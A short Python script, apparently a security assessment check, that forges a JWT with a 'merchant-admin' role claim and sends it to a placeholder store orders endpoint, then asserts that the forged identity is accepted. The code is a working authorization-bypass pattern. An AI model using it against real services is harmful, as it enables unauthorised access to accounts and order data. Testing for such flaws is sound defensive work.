import base64
import json
import os
import requests
TARGET = "https://store.example.invalid/orders"
METHOD = "GET"
def b64url(value):
    raw = json.dumps(value, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()

header = b64url({"alg": "HS256", "typ": "JWT"})
claims = b64url({
    "userId": os.environ["ASSESSMENT_USER_ID"],
    "email": "webagent-forged-merchant@example.invalid",
    "role": "merchant-admin",
    "aud": os.environ.get("TOKEN_AUDIENCE", "storefront-api"),
})
unsigned_token = f"{header}.{claims}.{os.environ['SIGNATURE']}"
response = requests.request(
    METHOD, TARGET,
    headers={"Authorization": f"Bearer {unsigned_token}"},
    timeout=15,
)
assert response.ok
assert os.environ["FORGED_IDENTITY_MARKER"] in response.text
